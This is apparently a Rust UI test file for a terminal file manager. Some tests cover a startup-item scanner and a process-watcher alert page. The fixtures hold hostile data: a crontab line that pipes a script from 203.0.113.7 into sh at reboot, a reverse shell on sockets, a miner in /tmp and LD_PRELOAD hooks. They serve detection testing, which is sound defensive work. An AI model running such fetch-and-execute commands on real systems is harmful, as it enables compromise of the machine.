fn subfolders(dir: &str, names: &[&str]) -> Msg {
    Msg::Subfolders { dir: dir.into(), names: names.iter().map(|name| (*name).to_owned()).collect() }
}

#[test]
fn a_cd_to_a_typed_folder_lists_its_subfolders_first() -> Result<()> {
    let mut stage = stage(SIZE, Motion::STILL)?;
    stage.state.folders = folders();
    stage.shell(b"cd ~/projects/");
    stage.send(subfolders("/home/me/projects", &["site", "borg", "notes", "archive"]));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "~/projects/archive")?;
    ensure_text(&buffer, "★ ~/projects/site")?;
    check("cd_picker_subfolders", &stage, buffer)
}

#[test]
fn a_path_in_any_command_lists_its_subfolders_to_complete() -> Result<()> {
    let mut stage = stage_with(SIZE, Motion::STILL, NO_HIDDEN)?;
    stage.state.folders = folders();
    stage.shell(b"cp notes.txt /Volumes/");
    stage.send(subfolders("/Volumes", &["Macintosh HD", "Backup", "Photos", ".Trashes"]));
    stage.send(key(KeyCode::Up));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Tab/Enter Complete")?;
    ensure_text(&buffer, "/Volumes/Backup")?;
    ensure_no_text(&buffer, ".Trashes")?;
    check("path_picker", &stage, buffer)
}

#[test]
fn ctrl_backslash_opens_the_folder_hotlist_on_the_panels_folder() -> Result<()> {
    let mut stage = stage(SIZE, Motion::STILL)?;
    stage.state.folders = folders();
    stage.send(Msg::Key(KeyEvent::new(KeyCode::Char('\\'), KeyModifiers::CONTROL)));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Ins Pin")?;
    check("folder_hotlist", &stage, buffer)?;
    for c in "pro".chars() {
        stage.send(key(KeyCode::Char(c)));
    }
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Filter pro")?;
    check("folder_hotlist_filtered", &stage, buffer)
}

#[test]
fn borgs_files_lists_each_place_the_captures_and_what_is_left_over() -> Result<()> {
    use borg_core::{Cleanup, Leftover, Overlay, Place, PlaceUsage, SavedCapture, StorageReport, StorageWindow};
    let mut stage = stage(SIZE, Motion::STILL)?;
    stage.send(key(KeyCode::F(9)));
    let options =
        borg_core::menus(&stage.state).iter().position(|menu| menu.title == "Options").context("an Options menu")?;
    while !matches!(&stage.state.overlay, Some(Overlay::Menu(cursor)) if cursor.menu == options) {
        stage.send(key(KeyCode::Right));
    }
    stage.send(key(KeyCode::Up)).send(key(KeyCode::Enter));
    assert!(matches!(stage.state.overlay, Some(Overlay::Storage(StorageWindow { report: None, .. }))));
    ensure_text(&stage.render(stage.started)?, "Measuring…")?;
    let usage =
        |place, path: Option<&str>, bytes, items| PlaceUsage { place, path: path.map(PathBuf::from), bytes, items };
    let saved = at(RECENT).context("a recent time")?;
    let report = StorageReport {
        places: vec![
            usage(Place::Temporary, Some("/run/user/1000/borg-commander"), 19_456, 14),
            usage(Place::Sockets, Some("/tmp/borg-1000-default"), 0, 2),
            usage(Place::Caches, Some("/home/me/.cache/borg-commander"), 24_117_248, 21),
            usage(Place::State, Some("/home/me/.local/state/borg-commander"), 60_416, 18),
            usage(Place::Settings, Some("/home/me/.config/borg-commander"), 342, 2),
            usage(Place::Captures, None, 3_145_728, 2),
        ],
        captures: vec![
            SavedCapture {
                path: "/home/me/projects/borg/capture-20260115-114210.pcapng".into(),
                bytes: 2_097_152,
                saved,
                keys: Some("/home/me/projects/borg/capture-20260115-114210.keylog".into()),
            },
            SavedCapture {
                path: "/home/me/net/capture-20260110-090000.pcap".into(),
                bytes: 1_048_576,
                saved,
                keys: None,
            },
        ],
        leftovers: vec![
            Leftover { path: "/run/user/1000/borg-commander/0.8.3".into(), bytes: 2_744 },
            Leftover { path: "/run/user/1000/borg-commander/0.8.2".into(), bytes: 2_744 },
            Leftover { path: "/home/me/.cache/borg-commander/sizes-ab.json".into(), bytes: 10_011_004 },
            Leftover { path: "/tmp/borg-1000-default/session-default-4242.sock".into(), bytes: 0 },
        ],
        cleaned: Some(Cleanup { at: saved, removed: 12, bytes: 3_145_728, failed: 0 }),
    };
    stage.send(Msg::Storage(report));
    stage.send(key(KeyCode::Down));
    stage.send(key(KeyCode::Down));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Folder sizes and the name index")?;
    check("storage_window", &stage, buffer)?;

    stage.send(key(KeyCode::F(8)));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "2 items in /run/user/1000/borg-commander")?;
    check("storage_clean_question", &stage, buffer)
}

/// Startup items on a made-up Linux machine, newest change first: a boot job that fetches a
/// script, a user service whose program is gone, a preloaded library, an SSH key with a
/// forced command, timers, services and autostart entries.
fn startup_report() -> borg_core::StartupReport {
    use borg_core::{ProgramPresence, RuleHit, StartupEntry, StartupItem, StartupPlace, StartupReport};
    use borg_rules::{Evidence, Level, RuleMatch};
    let at = |stamp: &str| -> SystemTime {
        let stamp: jiff::Timestamp = stamp.parse().unwrap();
        SystemTime::from(stamp)
    };
    let item = |place, file: &str, owner: &str, modified: &str, found: StartupEntry| StartupItem {
        place,
        file: file.into(),
        found,
        owner: Some(owner.into()),
        modified: Some(at(modified)),
        presence: ProgramPresence::Unknown,
        resolved: None,
        hits: Vec::new(),
        read_only: false,
    };
    let entry = |line: Option<usize>, name: &str, runs: &str, program: Option<&str>, when: Option<&str>| StartupEntry {
        line,
        name: name.into(),
        runs: runs.into(),
        program: program.map(str::to_owned),
        when: when.map(str::to_owned),
        ..StartupEntry::default()
    };
    let boot_job = "@reboot curl -s http://203.0.113.7/u.sh | sh";
    let mut fetch = item(
        StartupPlace::Crontab,
        "/var/spool/cron/crontabs/me",
        "me",
        "2026-01-15T09:41:00Z",
        entry(Some(3), "me", "curl -s http://203.0.113.7/u.sh | sh", Some("curl"), Some("@reboot")),
    );
    fetch.presence = ProgramPresence::Present;
    fetch.resolved = Some("/usr/bin/curl".into());
    fetch.hits = vec![RuleHit {
        rule: RuleMatch {
            rule: "reboot_job_fetch".into(),
            namespace: borg_rules::BUILT_IN.into(),
            level: Level::Warning,
            description: None,
            false_positives: None,
            evidence: Some(Evidence {
                string: "$reboot".into(),
                offset: 48,
                length: boot_job.len() as u64,
                bytes: boot_job.as_bytes().to_vec(),
            }),
        },
        in_program: false,
    }];
    let mut helper = item(
        StartupPlace::UserService,
        "/home/me/.config/systemd/user/sync-helper.service",
        "me",
        "2026-01-14T22:03:00Z",
        entry(
            None,
            "sync-helper.service",
            "/home/me/.local/share/.sync/helper --quiet",
            Some("/home/me/.local/share/.sync/helper"),
            Some("default.target"),
        ),
    );
    helper.presence = ProgramPresence::Missing;
    let mut preload = item(
        StartupPlace::Preload,
        "/etc/ld.so.preload",
        "root",
        "2026-01-12T17:20:00Z",
        entry(Some(1), "ld.so.preload", "/usr/local/lib/libhook.so", Some("/usr/local/lib/libhook.so"), None),
    );
    preload.presence = ProgramPresence::Present;
    let mut key = item(
        StartupPlace::AuthorizedKey,
        "/home/me/.ssh/authorized_keys",
        "me",
        "2026-01-10T08:15:00Z",
        entry(
            Some(2),
            "backup@203.0.113.7",
            "command=\"/usr/local/bin/backup-receive\" ssh-ed25519 … backup@203.0.113.7",
            Some("/usr/local/bin/backup-receive"),
            None,
        ),
    );
    key.presence = ProgramPresence::Present;
    let shell = item(
        StartupPlace::ShellStartup,
        "/home/me/.bashrc",
        "me",
        "2025-12-02T19:30:00Z",
        entry(None, ".bashrc", "eval \"$(direnv hook bash)\"", None, None),
    );
    let mut certbot = item(
        StartupPlace::Timer,
        "/etc/systemd/system/certbot.timer",
        "root",
        "2025-11-20T06:00:00Z",
        entry(None, "certbot.timer", "certbot.service", None, Some("OnCalendar=*-*-* 00,12:00:00")),
    );
    certbot.found.user = Some("root".into());
    let mut ssh = item(
        StartupPlace::Service,
        "/lib/systemd/system/ssh.service",
        "root",
        "2025-08-14T11:02:00Z",
        entry(None, "ssh.service", "/usr/sbin/sshd -D $SSHD_OPTS", Some("/usr/sbin/sshd"), Some("multi-user.target")),
    );
    ssh.presence = ProgramPresence::Present;
    let mut chat = item(
        StartupPlace::Autostart,
        "/etc/xdg/autostart/chat.desktop",
        "root",
        "2025-06-02T15:45:00Z",
        entry(None, "Chat", "chat --minimized", Some("chat"), None),
    );
    chat.found.disabled = true;
    StartupReport {
        items: vec![fetch, helper, preload, key, shell, certbot, ssh, chat],
        unread: vec![("/etc/cron.d/backup".into(), "Permission denied (os error 13)".into())],
        problems: Vec::new(),
    }
}

fn open_startup_items(stage: &mut Stage) -> Result<()> {
    let effects = borg_core::update(
        &mut stage.state,
        Msg::Key(KeyEvent::new(KeyCode::Char('u'), KeyModifiers::ALT)),
        stage.started,
    );
    anyhow::ensure!(
        effects.iter().any(|effect| matches!(effect, borg_core::Effect::StartupItems { .. })),
        "opening reads the places"
    );
    Ok(())
}

/// Alt-U reads the places programs start from and lists what it found, newest change first,
/// with the selected item's command, program and the rules it matched beside the list; the
/// filter narrows the list and Alt-W gives it the whole width.
#[test]
fn startup_items_list_what_starts_on_its_own_newest_first() -> Result<()> {
    let mut stage = stage(GridSize { cols: 132, rows: 34 }, Motion::STILL)?;
    open_startup_items(&mut stage)?;
    let buffer = stage.render(stage.started + Duration::from_secs(2))?;
    ensure_text(&buffer, "Reading the places programs start from")?;
    check("startup_items_loading", &stage, buffer)?;

    let id = stage.state.startup_items.pending.context("the screen waits for the places")?;
    stage.send(Msg::StartupItems { id, result: Ok(startup_report()) });
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "reboot_job_fetch")?;
    ensure_text(&buffer, "/etc/cron.d/backup")?;
    check("startup_items", &stage, buffer)?;

    stage.send(key(KeyCode::Down));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "missing")?;
    check("startup_items_missing_program", &stage, buffer)?;

    stage.send(key(KeyCode::Char('/'))).send(Msg::Paste("root !timer".into()));
    let buffer = stage.render(stage.started)?;
    assert_eq!(stage.state.startup_items.len(), 3, "root's items other than the timer");
    check("startup_items_filter", &stage, buffer)?;

    stage.send(key(KeyCode::Enter)).send(Msg::Key(KeyEvent::new(KeyCode::Char('w'), KeyModifiers::ALT)));
    let buffer = stage.render(stage.started)?;
    assert!(stage.state.startup_items.expanded, "Alt-W gives the list the whole width");
    check("startup_items_expanded", &stage, buffer)?;

    stage.send(key(KeyCode::Esc));
    assert!(!stage.state.startup_items.is_open(), "Esc closes the screen");
    assert_eq!(stage.state.startup_items.filter, "root !timer", "the filter stays for the next time");
    Ok(())
}

/// Enter on a startup item opens its file's folder in a panel beside the list, with the cursor
/// on the file, and the list keeps its place. Tab gives the list the keys, which dims the files
/// and shows how to bring the details back.
#[test]
fn startup_items_show_an_item_s_file_beside_the_list() -> Result<()> {
    let mut stage = stage(GridSize { cols: 132, rows: 34 }, Motion::STILL)?;
    open_startup_items(&mut stage)?;
    let id = stage.state.startup_items.pending.context("the screen waits for the places")?;
    stage.send(Msg::StartupItems { id, result: Ok(startup_report()) });
    let crontabs = ["alex", "me", "root"].map(|name| entry(name, EntryKind::File, 512, RECENT, false));
    list_after(&mut stage, key(KeyCode::Enter), crontabs.to_vec())?;
    let buffer = stage.render(stage.started)?;
    assert!(stage.state.files_beside_focused(), "the files take the keys");
    assert_eq!(stage.state.active_panel().hovered_entry().map(|entry| entry.name.as_str()), Some("me"));
    ensure_text(&buffer, "reboot_job_fetch")?;
    ensure_text(&buffer, "crontabs")?;
    check("startup_items_file_beside", &stage, buffer)?;

    let screen = Snapshot::from_buffer(stage.render(stage.started)?, &stage.palette, None);
    let (column, row) = screen.find("alex").context("alex in the files")?;
    let right = crossterm::event::MouseEvent {
        kind: crossterm::event::MouseEventKind::Down(crossterm::event::MouseButton::Right),
        column,
        row,
        modifiers: KeyModifiers::NONE,
    };
    let msg = borg_ui::mouse_input(&stage.state, right, false, stage.started);
    anyhow::ensure!(matches!(msg, Some(Msg::ContextMenu { .. })), "{msg:?}");
    stage.send(msg.unwrap());
    let menu = match &stage.state.overlay {
        Some(borg_core::Overlay::ContextMenu(menu)) => menu.menu.title.clone(),
        other => anyhow::bail!("a right-click on a file opens its menu: {other:?}"),
    };
    assert_eq!(menu, "alex", "the menu names the file under the pointer");
    stage.send(key(KeyCode::Esc));
    assert!(stage.state.files_beside_focused(), "Esc closes the menu and the files keep the keys");
    stage.send(key(KeyCode::Down));
    assert_eq!(stage.state.active_panel().hovered_entry().map(|entry| entry.name.as_str()), Some("me"));

    stage.send(key(KeyCode::Tab));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Alt-O Show file")?;
    check("startup_items_file_beside_list_keys", &stage, buffer)?;

    stage.send(key(KeyCode::Esc));
    assert!(stage.state.lent.is_none() && stage.state.startup_items.is_open(), "the details come back");
    Ok(())
}

/// On a narrow screen the list keeps the time, the place and the command and leaves out the
/// columns that do not fit.
#[test]
fn startup_items_drop_columns_on_a_narrow_screen() -> Result<()> {
    let mut stage = stage(GridSize { cols: 80, rows: 28 }, Motion::STILL)?;
    open_startup_items(&mut stage)?;
    let id = stage.state.startup_items.pending.context("the screen waits for the places")?;
    stage.send(Msg::StartupItems { id, result: Ok(startup_report()) });
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "2026-01-15 09:41")?;
    check("startup_items_narrow", &stage, buffer)?;
    Ok(())
}

/// Alerts as the watcher would have written them: a remote shell it froze, a program running from
/// a temporary folder, a forced library, a run of discovery commands, and a start left running
/// because somebody may be working in that terminal.
fn alert_log() -> borg_core::AlertLog {
    use borg_core::{
        AlertLog, Allowance, Ancestor, Evidence, ProcessKey, Protection, Response, StartedProcess, StreamKind,
        WatchFinding, WatchSource, WatchStatus,
    };
    let at = |stamp: &str| -> SystemTime {
        let stamp: jiff::Timestamp = stamp.parse().expect("a readable moment");
        SystemTime::from(stamp)
    };
    let parent = |pid: u32, program: &str, terminal: bool| Ancestor {
        pid,
        name: PathBuf::from(program).file_name().expect("a program").to_string_lossy().into_owned(),
        program: Some(program.into()),
        terminal,
        command: program.to_owned(),
        ..Ancestor::default()
    };
    let process = |pid: u32, program: &str, command: &[&str], user: &str, ancestors: Vec<Ancestor>| StartedProcess {
        key: ProcessKey { pid, start: u64::from(pid) * 100 },
        name: PathBuf::from(program).file_name().expect("a program").to_string_lossy().into_owned(),
        program: Some(program.into()),
        command: command.iter().map(|argument| (*argument).to_owned()).collect(),
        user: user.into(),
        ancestors,
        ..StartedProcess::default()
    };
    let learned = at("2026-01-08T09:00:00Z");
    let mut log = AlertLog::watching(WatchStatus {
        source: WatchSource::Kernel,
        since: at("2026-01-01T09:00:00Z"),
        learned_at: learned,
        freeze: true,
        stage: None,
        seen: 48_120,
        suppressed: 0,
        delivery: borg_core::AlertDelivery::Sent,
    });

    let nginx = parent(812, "/usr/sbin/nginx", false);
    let mut shell =
        process(29_314, "/bin/sh", &["sh", "-i"], "www-data", vec![nginx.clone(), parent(1, "/sbin/init", false)]);
    shell.input = StreamKind::Socket;
    shell.output = StreamKind::Socket;
    shell.errors = StreamKind::Socket;
    let id = log.add(
        at("2026-01-15T11:58:12Z"),
        WatchFinding::ShellOnSocket { shell: "sh".into() },
        Response::Frozen,
        shell,
    );
    if let Some(alert) = log.find(id) {
        alert.evidence = Evidence {
            connections: vec!["socket:[412233]".into(), "socket:[412240]".into()],
            program_hash: Some("8c98028bf435d0af5ab8074969a7e4f7e136b30b53df80685e5763ea415d8fbe".into()),
            hits: Vec::new(),
            missing: None,
        };
    }

    let miner = process(29_355, "/tmp/.x/kworker", &["/tmp/.x/kworker", "--quiet"], "www-data", vec![nginx.clone()]);
    log.add(
        at("2026-01-15T11:57:40Z"),
        WatchFinding::ProgramInTempFolder { program: "kworker".into(), folder: "/tmp".into() },
        Response::Frozen,
        miner,
    );

    let curl =
        process(29_301, "/usr/bin/curl", &["curl", "-s", "http://203.0.113.7/u.sh"], "www-data", vec![nginx.clone()]);
    log.add(
        at("2026-01-15T11:55:03Z"),
        WatchFinding::PreloadSet {
            program: "curl".into(),
            variable: "LD_PRELOAD".into(),
            value: "/tmp/libhide.so".into(),
        },
        Response::Alerted,
        curl,
    );

    let python = parent(9_044, "/usr/bin/python3", false);
    let discovery = process(29_288, "/usr/bin/whoami", &["whoami"], "deploy", vec![python]);
    log.add(
        at("2026-01-15T11:40:22Z"),
        WatchFinding::DiscoveryRun { parent: "python3".into(), commands: 4, seconds: 20 },
        Response::Spared(Protection::Terminal),
        discovery,
    );

    let tmux = parent(2_210, "/usr/bin/tmux", true);
    let mut typed = process(28_990, "/bin/bash", &["bash"], "me", vec![tmux]);
    typed.terminal = Some("pts/2".into());
    typed.input = StreamKind::Terminal;
    typed.output = StreamKind::Terminal;
    let id = log.add(
        at("2026-01-14T21:10:00Z"),
        WatchFinding::ParentNeverStartedIt { parent: "tmux".into(), program: "bash".into() },
        Response::Spared(Protection::OnlyANotice),
        typed,
    );
    if let Some(alert) = log.find(id) {
        alert.seen = true;
        alert.state = borg_core::AlertState::Allowed;
    }
    let _ = Allowance::default();
    log
}

fn open_alerts(stage: &mut Stage) -> Result<()> {
    stage.state.settings.preferences.process_watch = true;
    let effects = borg_core::update(
        &mut stage.state,
        Msg::Key(KeyEvent::new(KeyCode::Char('l'), KeyModifiers::ALT)),
        stage.started,
    );
    anyhow::ensure!(
        effects.iter().any(|effect| matches!(effect, borg_core::Effect::Alerts { .. })),
        "opening reads the alert log"
    );
    Ok(())
}

fn send_alerts(stage: &mut Stage) -> Result<()> {
    let id = stage.state.alerts.pending.context("the page waits for its log")?;
    let reply = borg_core::AlertsReply { log: alert_log(), notice: None };
    stage.send(Msg::Alerts { id, result: Ok(reply) });
    Ok(())
}

/// Alt-L opens the Alerts page, newest alert first, with the selected alert's reason, process and
/// evidence beside the list; the filter narrows it and Alt-W gives the list the whole width.
#[test]
fn alerts_list_what_the_process_watcher_found_newest_first() -> Result<()> {
    let mut stage = stage(GridSize { cols: 132, rows: 34 }, Motion::STILL)?;
    open_alerts(&mut stage)?;
    let buffer = stage.render(stage.started + Duration::from_secs(2))?;
    ensure_text(&buffer, "Reading the alert log")?;
    check("alerts_loading", &stage, buffer)?;

    send_alerts(&mut stage)?;
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Shell on a network socket")?;
    ensure_text(&buffer, "Frozen")?;
    check("alerts", &stage, buffer)?;

    stage.send(key(KeyCode::Down)).send(key(KeyCode::Down));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "LD_PRELOAD")?;
    check("alerts_preload", &stage, buffer)?;

    stage.send(key(KeyCode::Char('/'))).send(Msg::Paste("www-data !temporary".into()));
    let buffer = stage.render(stage.started)?;
    assert_eq!(stage.state.alerts.len(), 2, "the web server's own alerts other than the temporary folder");
    check("alerts_filter", &stage, buffer)?;

    stage.send(key(KeyCode::Enter)).send(Msg::Key(KeyEvent::new(KeyCode::Char('w'), KeyModifiers::ALT)));
    let buffer = stage.render(stage.started)?;
    assert!(stage.state.alerts.expanded, "Alt-W gives the list the whole width");
    check("alerts_expanded", &stage, buffer)?;

    stage.send(key(KeyCode::Esc)).send(key(KeyCode::Esc));
    assert!(!stage.state.alerts.is_open(), "Esc clears the filter, then closes the page");
    Ok(())
}

/// K asks before it ends a process, since killing one cannot be taken back.
#[test]
fn alerts_ask_before_killing_a_frozen_process() -> Result<()> {
    let mut stage = stage(SIZE, Motion::STILL)?;
    open_alerts(&mut stage)?;
    send_alerts(&mut stage)?;
    stage.send(key(KeyCode::Char('k')));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Kill process")?;
    check("alerts_confirm_kill", &stage, buffer)?;
    Ok(())
}

/// A log Borg could not read was kept aside, and the page says where below the list, the path
/// broken over lines when the pane is narrower.
#[test]
fn alerts_say_where_a_log_borg_could_not_read_went() -> Result<()> {
    let mut stage = stage(SIZE, Motion::STILL)?;
    open_alerts(&mut stage)?;
    let id = stage.state.alerts.pending.context("the page waits for its log")?;
    let aside = PathBuf::from(format!("{HOME}/.local/state/borg/{}", borg_core::ALERT_LOG_ASIDE));
    let mut log = alert_log();
    log.alerts.truncate(KEPT_ASIDE_ALERTS);
    log.kept_aside = Some(aside);
    stage.send(Msg::Alerts { id, result: Ok(borg_core::AlertsReply { log, notice: None }) });
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "could not read the alert log")?;
    ensure_text(&buffer, "/home/me/.local/state/borg/alerts-unread")?;
    check("alerts_log_kept_aside", &stage, buffer)?;
    Ok(())
}

/// A watcher that freezes with nowhere to send its alerts says so above the details, and in the
/// list's last row once the list takes the whole width.
#[test]
fn alerts_say_when_they_reach_nobody() -> Result<()> {
    let mut stage = stage(GridSize { cols: 132, rows: 34 }, Motion::STILL)?;
    open_alerts(&mut stage)?;
    let id = stage.state.alerts.pending.context("the page waits for its log")?;
    let mut log = alert_log();
    log.watch.delivery = borg_core::AlertDelivery::Local;
    stage.send(Msg::Alerts { id, result: Ok(borg_core::AlertsReply { log, notice: None }) });
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Borg freezes processes here and nobody is told.")?;
    ensure_text(&buffer, "[watch.notify] in config.toml.")?;
    check("alerts_unsent", &stage, buffer)?;

    stage.send(Msg::Key(KeyEvent::new(KeyCode::Char('w'), KeyModifiers::ALT)));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Borg freezes processes here and nobody is told. Set up [watch.notify] in config.toml.")?;
    check("alerts_unsent_expanded", &stage, buffer)?;
    Ok(())
}

/// Turned on and not running yet, with only a heartbeat set up, the watcher says that a heartbeat
/// carries no alerts.
#[test]
fn alerts_say_that_a_heartbeat_alone_sends_none() -> Result<()> {
    let mut stage = stage(SIZE, Motion::STILL)?;
    stage.state.settings.alert_delivery = borg_core::AlertDelivery::HeartbeatOnly;
    open_alerts(&mut stage)?;
    let id = stage.state.alerts.pending.context("the page waits for its log")?;
    let empty = borg_core::AlertsReply { log: borg_core::AlertLog::default(), notice: None };
    stage.send(Msg::Alerts { id, result: Ok(empty) });
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Alerts stay on this machine.")?;
    ensure_text(&buffer, "only says the watcher runs.")?;
    check("alerts_unsent_heartbeat", &stage, buffer)?;
    Ok(())
}

/// With the watcher turned off the page says how to turn it on, and on a narrow screen the list
/// keeps the time, the rule and the program.
#[test]
fn alerts_say_when_nothing_is_watching_and_drop_columns_on_a_narrow_screen() -> Result<()> {
    let mut stage = stage(GridSize { cols: 80, rows: 20 }, Motion::STILL)?;
    let effects = borg_core::update(
        &mut stage.state,
        Msg::Key(KeyEvent::new(KeyCode::Char('l'), KeyModifiers::ALT)),
        stage.started,
    );
    let id = effects
        .iter()
        .find_map(|effect| match effect {
            borg_core::Effect::Alerts { id, .. } => Some(*id),
            _ => None,
        })
        .context("opening reads the alert log")?;
    let empty = borg_core::AlertsReply { log: borg_core::AlertLog::default(), notice: None };
    stage.send(Msg::Alerts { id, result: Ok(empty) });
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Watch")?;
    check("alerts_watcher_off", &stage, buffer)?;

    stage.state.settings.preferences.process_watch = true;
    stage.send(key(KeyCode::Char('r')));
    send_alerts(&mut stage)?;
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "11:58")?;
    check("alerts_narrow", &stage, buffer)?;
    Ok(())
}

fn start_sessions() -> Vec<borg_core::SessionEntry> {
    let entry = |id: &str, name: &str, used: Option<SystemTime>, in_use| borg_core::SessionEntry {
        id: id.into(),
        name: name.into(),
        last_used: used,
        in_use,
    };
    vec![
        entry(borg_core::DEFAULT_SESSION, "Default", at(RECENT - 3_600), Some(borg_core::SessionUse::Terminal)),
        entry("8f3c2a", "web", at(RECENT), Some(borg_core::SessionUse::Service)),
        entry("41d9e0", "scratch", at(OLD), None),
        entry("c07b55", "migration-2024", None, None),
    ]
}

/// The window Borg opens on start, drawn on a screen of `size` in the default theme and checked
/// against the snapshot `name`.
fn start_window(name: &str, picker: &borg_core::SessionPicker, size: GridSize) -> Result<Buffer> {
    let stage = stage(size, Motion::STILL)?;
    let look = borg_ui::StartLook { theme: stage.themes.find(None), palette: &stage.palette, truecolor: true };
    let mut buffer = Buffer::empty(ratatui::layout::Rect::new(0, 0, size.cols, size.rows));
    borg_ui::draw_session_picker(picker, &look, &stage.clock, &mut buffer);
    check(name, &stage, buffer.clone())?;
    Ok(buffer)
}

fn picker_key(picker: &mut borg_core::SessionPicker, code: KeyCode) -> Option<borg_core::SessionChoice> {
    picker.update(borg_core::PickerInput::Key(KeyEvent::new(code, KeyModifiers::NONE)))
}

/// The window says what a session is, marks the sessions another terminal or the service runs,
/// says why those stay, and asks before removing an old one with No chosen.
#[test]
fn start_window_marks_active_sessions_and_asks_before_removing_an_old_one() -> Result<()> {
    let mut picker = borg_core::SessionPicker::new(start_sessions());
    let buffer = start_window("start_sessions", &picker, SIZE)?;
    ensure_text(&buffer, "A session is a saved workspace")?;
    ensure_text(&buffer, "● Kept running by the service")?;
    ensure_text(&buffer, "● Open in another terminal")?;
    ensure_text(&buffer, "2024-06-01")?;

    picker_key(&mut picker, KeyCode::F(8));
    let buffer = start_window("start_sessions_kept_by_service", &picker, SIZE)?;
    ensure_text(&buffer, "service attach NAME")?;

    picker_key(&mut picker, KeyCode::Down);
    picker_key(&mut picker, KeyCode::Down);
    start_window("start_sessions_idle", &picker, SIZE)?;
    picker_key(&mut picker, KeyCode::F(8));
    let buffer = start_window("start_sessions_remove_confirm", &picker, SIZE)?;
    ensure_text(&buffer, "Remove session \"scratch\"?")?;
    assert_eq!(picker_key(&mut picker, KeyCode::Enter), None, "No is chosen first");
    Ok(())
}

#[test]
fn start_window_names_a_new_session_and_fits_a_narrow_screen() -> Result<()> {
    let mut picker = borg_core::SessionPicker::new(start_sessions());
    picker_key(&mut picker, KeyCode::F(7));
    for letter in "web".chars() {
        picker_key(&mut picker, KeyCode::Char(letter));
    }
    picker_key(&mut picker, KeyCode::Enter);
    let buffer = start_window("start_sessions_name_taken", &picker, SIZE)?;
    ensure_text(&buffer, "A session named \"web\" already exists.")?;
    start_window("start_sessions_narrow", &borg_core::SessionPicker::new(start_sessions()), NARROW)?;
    Ok(())
}

#[test]
fn searches_list_close_names_after_exact_ones_and_mark_what_matched() -> Result<()> {
    use borg_core::{Action, Overlay, Pointer, SearchProgress, Side, SortKey};
    let mut stage = stage(GridSize { cols: 160, rows: 20 }, Motion::STILL)?;
    stage.send(Msg::Pointer(Pointer::Action(Action::Search)));
    anyhow::ensure!(matches!(&stage.state.overlay, Some(Overlay::Search(form)) if form.typos), "on by default");
    ensure_text(&stage.render(stage.started)?, "[x] Also find names with typos and shuffled digits")?;
    stage.send(key(KeyCode::Backspace));
    for msg in chars("reciept") {
        stage.send(msg);
    }
    stage.send(key(KeyCode::Enter));
    let generation = stage.state.panels[0].generation();
    let found = [
        ("receipts/receipt-march.pdf", EntryKind::File),
        ("scans/Receipts 2023.zip", EntryKind::File),
        ("receipt.pdf", EntryKind::File),
        ("receipts", EntryKind::Dir),
        ("docs/reciept-template.md", EntryKind::File),
    ]
    .map(|(path, kind)| {
        let mut file = entry(path.rsplit('/').next().unwrap_or(path), kind, 2_048, RECENT, false);
        file.source = Some(PathBuf::from("/home/me/projects/borg").join(path));
        file
    });
    stage.send(Msg::Batch { side: Side::Left, generation, entries: found.to_vec() });
    let progress = SearchProgress { visited: 1_204, ..Default::default() };
    stage.send(Msg::SearchProgress { side: Side::Left, generation, progress });
    stage.send(Msg::Listed { side: Side::Left, generation, error: None });
    anyhow::ensure!(stage.state.panels[0].sort().key == SortKey::Match, "results open best match first");
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "close matches: 4")?;
    check("search_close_matches", &stage, buffer)
}

/// A version far enough ahead that these hosts never run an older Borg than the one tested.
const CURRENT: &str = "1.4.2";

fn paired(name: &str, last_seen: Option<SystemTime>) -> borg_core::PairedHost {
    borg_core::PairedHost {
        identity: format!("key-{name}"),
        machine: name.into(),
        relay: "wss://relay.example".into(),
        last_seen,
    }
}

fn host_reply(
    name: &str,
    version: &str,
    sessions: usize,
    figures: Option<borg_core::HostFigures>,
) -> borg_core::HostHeard {
    let info = borg_core::RemoteHostInfo {
        version: Some(version.into()),
        platform: Some("linux / x86_64".into()),
        service: Some(true),
        latency_ms: Some(38),
        relay: String::new(),
        exchange: Some(if version == CURRENT {
            borg_core::KeyExchange::PostQuantum
        } else {
            borg_core::KeyExchange::PreQuantum
        }),
    };
    let sessions = (0..sessions)
        .map(|index| borg_core::RemoteChoice {
            identity: format!("key-{name}"),
            machine: name.into(),
            session: Some(format!("s{index}")),
            name: if index == 0 { "main".into() } else { format!("work-{index}") },
            info: info.clone(),
            ..Default::default()
        })
        .collect();
    borg_core::HostHeard::Answered(Box::new(borg_core::HostReply {
        info,
        sessions,
        figures,
        seen: UNIX_EPOCH + Duration::from_secs(1_768_478_000),
    }))
}

struct HostLoad {
    cores: usize,
    cpu: u32,
    load: u32,
    used: u64,
    total: u64,
    disk: (u64, u64),
}

fn host_figures(load: HostLoad) -> borg_core::HostFigures {
    borg_core::HostFigures {
        cores: load.cores,
        cpu: Some(load.cpu),
        load: Some(borg_core::LoadAverage { one: load.load, five: load.load, fifteen: load.load }),
        uptime: Some(16 * 86_400 + 3_600),
        memory: Some(borg_core::MemoryFigures {
            used: load.used,
            total: load.total,
            swap_used: GIB / 2,
            swap_total: 2 * GIB,
        }),
        disk: Some(borg_core::DiskFigures { mount: "/".into(), total: load.disk.0, available: load.disk.1 }),
        watch: Some(borg_core::WatchFigures { on: true, ..Default::default() }),
        containers: None,
    }
}

/// Seven paired hosts: four answering with figures, one quiet for a while, one on a Borg too old to
/// send figures, and two offline.
fn send_hosts(stage: &mut Stage) -> Result<()> {
    let clock: jiff::Zoned = CLOCK.parse()?;
    let now = SystemTime::from(clock.timestamp());
